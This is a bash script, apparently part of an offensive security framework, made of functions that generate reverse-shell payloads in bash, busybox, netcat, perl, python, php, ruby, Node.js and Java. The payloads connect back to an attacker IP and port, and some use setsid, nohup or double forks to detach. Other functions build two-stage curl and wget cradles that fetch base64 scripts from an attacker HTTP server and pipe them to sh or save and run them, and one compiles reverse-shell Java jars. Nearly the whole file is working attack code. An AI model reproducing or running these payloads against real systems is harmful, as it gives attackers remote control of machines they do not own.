#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")


prepare_generic_linux_shell() {
    if [ -z "$host_port" ]; then
        host_port=4444  # Default reverse shell port
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    if [[ -z $default_shell ]]; then
        default_shell="/bin/bash"
    fi   
}

get_bash_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell='bash -i >& /dev/tcp/'"$host_ip"'/'"$host_port"' 0>&1'
    if [[ ! -z "$use_setsid" ]] && [[ "$use_setsid" == "true" ]]; then
        reverse_shell='setsid '"$reverse_shell"' &'
    elif [[ ! -z "$no_hup" ]] && [[ "$no_hup" == "true" ]]; then
        reverse_shell='nohup '"$reverse_shell"' &'
    elif [[ -z $use_double_fork ]] || [[ "$use_double_fork" == "true" ]]; then
        reverse_shell='( ('"$reverse_shell"') & ) &'        
    fi
    if [[ ! -z "$reverse_type" ]] && ( [[ $reverse_type == "java_exec" ]] || [[ $reverse_type == "java.exec" ]] ); then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"bash\", \"-c\" , \"$reverse_shell\"}"
    elif [[ -z "$reverse_type" ]] || [[ "$reverse_type" != "minimal" ]]; then
        reverse_shell="bash -c \"$reverse_shell\""
    fi
    echo "$reverse_shell"
}

get_busybox_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell="busybox nc \"$host_ip\" \"$host_port\" -e \"$default_shell\""
    if [[ -z "$no_hup" ]] || [[ "$no_hup" == "true" ]]; then
        reverse_shell='nohup '"$reverse_shell"' &'
    fi
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell="{\"busybox\", \"nc\" , \"$host_ip\", \"$host_port\", \"-e\", \"$default_shell\"}"
    fi
    echo "$reverse_shell"
}

get_perl_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell=''\''use Socket;$i="'"$host_ip"'";$p='"$host_port"';socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("'"$default_shell"' -i");};'\'''
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"perl\", \"-e\" , \"$reverse_shell\"}"
    elif [[ -z $reverse_type ]] || [[ $reverse_type != "minimal" ]]; then
        reverse_shell="perl -e $reverse_shell"
    fi
    echo "$reverse_shell"

}

get_python_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell='import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("'$host_ip'",'$host_port'));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.Popen(["'$default_shell'", "-i"], preexec_fn=os.setsid);'
    #local reverse_shell="import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$host_ip\",'$host_port'));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"$default_shell\")"
    #local reverse_shell="import socket,os;s=socket.socket();s.connect((\"$host_ip\",'$host_port'));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"$default_shell\")"
    local python_exe=""
    if [[ -z $python_version ]]; then
        #assume it is 3.5 - 3.10
        python_exe="python3"
    elif [[ $python_version == "2" ]]; then
        python_exe="python"
        reverse_shell='import sys,subprocess,socket,os,pty;s=socket.socket();s.connect(("'$host_ip'",'$host_port'));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.Popen(["'$default_shell'", "-i"], preexec_fn=os.setsid, close_fds=True);'
    elif [[ $python_version == "3" ]]; then
        python_exe="python3"
    elif [[ $python_version == "3.11" ]]; then
        #for 3.11 and above we should use process groups to detach the shell, but it's not working well
        #stick to the old method for now
        reverse_shell='import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("'$host_ip'",'$host_port'));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.Popen(["'$default_shell'", "-i"], process_group=0);'
        python_exe="python3"
    else
        python_exe="python3"
    fi

    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"$python_exe\", \"-c\" , \"$reverse_shell\"}"
    elif [[ -z "$reverse_type" ]] || [[ "$reverse_type" != "minimal" ]]; then
        reverse_shell="$python_exe -c '$reverse_shell'"
    fi
    echo "$reverse_shell"
}

get_nc_reverse_shell_simple() {
    prepare_generic_linux_shell
    local reverse_shell="nc $host_ip $host_port -e \"$default_shell\""
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell="{\"nc\", \"$host_ip\" , \"$host_port\", \"-e\", \"$default_shell\"}"
    fi
    echo "$reverse_shell"
}

get_nc_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell="rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|$default_shell -i 2>&1|nc $host_ip $host_port >/tmp/f"
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"$default_shell\", \"-c\" , \"$reverse_shell\"}"
    fi
    echo "$reverse_shell"
}

get_php_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell="\$sock=fsockopen(\"$host_ip\",$host_port);\$proc=proc_open(\"$default_shell -i\", array(0=>\$sock, 1=>\$sock, 2=>\$sock),\$pipes);"
    #local reverse_shell="\$sock=fsockopen(\"$host_ip\",$host_port);exec(\"/bin/sh -i <&3 >&3 2>&3\");"
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"php\", \"-r\" , \"$reverse_shell\"}"
    elif [[ -z $reverse_type ]] || [[ $reverse_type != "minimal" ]]; then
        reverse_shell="php -r '$reverse_shell'"
    fi
    echo "$reverse_shell"

}

get_ruby_reverse_shell() {
    prepare_generic_linux_shell
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    # Determine dup2 value based on architecture
    local dup2=""
    if [[ $target_arch == "x86" ]]; then
        dup2="63"
    else
        dup2="33"
    fi
    local reverse_shell="require 'socket'; s=TCPSocket.open(\"$host_ip\",$host_port); [0,1,2].each{|fd| syscall($dup2,s.fileno,fd)}; exec(\"$default_shell -i\")"
    if [[ ! -z $reverse_type ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"ruby\", \"-e\" , \"$reverse_shell\"}"
    elif [[ -z $reverse_type ]] || [[ $reverse_type != "minimal" ]]; then
        reverse_shell="ruby -e '$reverse_shell'"
    fi
    echo "$reverse_shell"
}

get_twostage_reverse_shell() {
    if [[ -z $cmd ]]; then
        cmd=$(get_bash_reverse_shell)
        if [[ -z $two_stage_option ]] || [[ "$two_stage_option" != *"no_base64"* ]]; then
            cmd=$(encode_bash_payload "$cmd")
        fi
    fi
    local shell_name="reverse_shell"
    if [[ ! -z $shell_number ]]; then
        shell_name+="_$shell_number"
    fi
    
    if [[ -z $shell_extension ]]; then
        shell_extension="txt"
    fi
    local exploit_path=""
    local directory_name=""
    directory_name=$(basename "$PWD")
    if [[ $directory_name != *$project_name* ]]; then
         exploit_path="$(echo $PWD | sed -E "s/.*$project_name\/(.*)/\1/g")/"
    fi
    if [[ -z $reverse_shell_script_name ]]; then
        reverse_shell_script_name="reverse_shell.sh"
    fi
    echo "$exploit_path" >> $trail_log
    echo '#!/bin/bash' > "$reverse_shell_script_name"
    echo "$cmd" >> "$reverse_shell_script_name"
    local cradle_option=" | base64 -d | sh"
    if [[ -z $two_stage_option ]] || [[ "$two_stage_option" != *"no_base64"* ]]; then
        shell_name+=".b64"
        base64 -w0 "$reverse_shell_script_name" > "$shell_name"
    else
        shell_name+=".$shell_extension"
        cp "$reverse_shell_script_name" "$shell_name"
        cradle_option=" | sh"
    fi
    if [[ ! -z $two_stage_option ]] && [[ "$two_stage_option" == *"wget_runscript"* ]]; then
        local wget_cmd
        if [[ $two_stage_option == *"no_base64"* ]]; then
            wget_cmd="wget http://$http_ip:$http_port/$exploit_path$shell_name -O /tmp/$shell_name;"
            wget_cmd+="chmod +x /tmp/$shell_name;"
            wget_cmd+="/tmp/$shell_name;"
        else
            wget_cmd="wget http://$http_ip:$http_port/$exploit_path$shell_name -O /tmp/$shell_name;"
            wget_cmd+="base64 -d /tmp/$shell_name > /tmp/$shell_name.$shell_extension;"
            wget_cmd+="chmod +x /tmp/$shell_name.$shell_extension;"
            wget_cmd+="/tmp/$shell_name.$shell_extension;"
        fi
        echo "$wget_cmd"
        return 0
    elif [[ ! -z $two_stage_option ]] && [[ "$two_stage_option" == *"wget"* ]]; then
        echo "wget -qO- http://$http_ip:$http_port/$exploit_path$shell_name $cradle_option"
        return 0
    elif [[ ! -z $two_stage_option ]] && [[ "$two_stage_option" == *"curl_runscript"* ]]; then
        local curl_cmd
        if [[ $two_stage_option == *"no_base64"* ]]; then
            curl_cmd="curl -s http://$http_ip:$http_port/$exploit_path$shell_name -o /tmp/$shell_name;"
            curl_cmd+="chmod +x /tmp/$shell_name;"
            curl_cmd+="/tmp/$shell_name;"
        else
            curl_cmd="curl -s http://$http_ip:$http_port/$exploit_path$shell_name -o /tmp/$shell_name;"
            curl_cmd+="base64 -d /tmp/$shell_name > /tmp/$shell_name.$shell_extension;"
            curl_cmd+="chmod +x /tmp/$shell_name.$shell_extension;"
            curl_cmd+="/tmp/$shell_name.$shell_extension;"
        fi
        echo "$curl_cmd"
        return 0
    else
        echo "curl http://$http_ip:$http_port/$exploit_path$shell_name $cradle_option"
    fi
    
}

get_nodejs_reverse_shell() {

    if [[ -z $target_cmd ]]; then
        target_cmd="/bin/bash"
    fi
    local reverse_shell="
const net = require(\"net\")
const cp = require(\"child_process\")
sh = cp.spawn(\"$target_cmd\", []);
var client = new net.Socket();
client.connect($host_port, \"$host_ip\", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
});"
    output_cmd="$reverse_shell"
    echo "$reverse_shell"

}

get_nodejs_reverse_shell_2() {
    prepare_generic_linux_shell
    if [[ -z $cmd ]]; then
        cmd=$(get_bash_reverse_shell)
    fi
    local reverse_shell="require(\"child_process\").exec(\"$cmd\")"
    echo "$reverse_shell"
}

get_java_reverse_shell() {

    if [[ -z $cmd ]]; then
        local reverse_type="java.exec"
        cmd=$(get_bash_reverse_shell)
    fi
    local reverse_shell="Runtime.getRuntime().exec(new String[]$cmd)"
    echo "$reverse_shell"
    
}

get_java_reverse_shell_jar() {

    if [[ -z $cmd ]]; then
        local reverse_type="java.exec"
        cmd=$(get_bash_reverse_shell)        
    fi
    target_classname="ReverseShell_${host_ip}_${host_port}"
    target_classname=$(echo "$target_classname" | sed 's/[^a-zA-Z0-9_]/_/g')
    local reverse_class="
public class $target_classname {
    public static void main(String[] args) throws Exception {
        String [] command = $cmd;
        Runtime.getRuntime().exec(command);
    }
}
"
    if [[ -z $java_version ]]; then
        java_version=11
    fi
    jarfile_name="$target_classname.jar";
    echo "$reverse_class" > $target_classname.java
    javac --release $java_version $target_classname.java
    jar cfe $target_classname.jar $target_classname $target_classname.class

}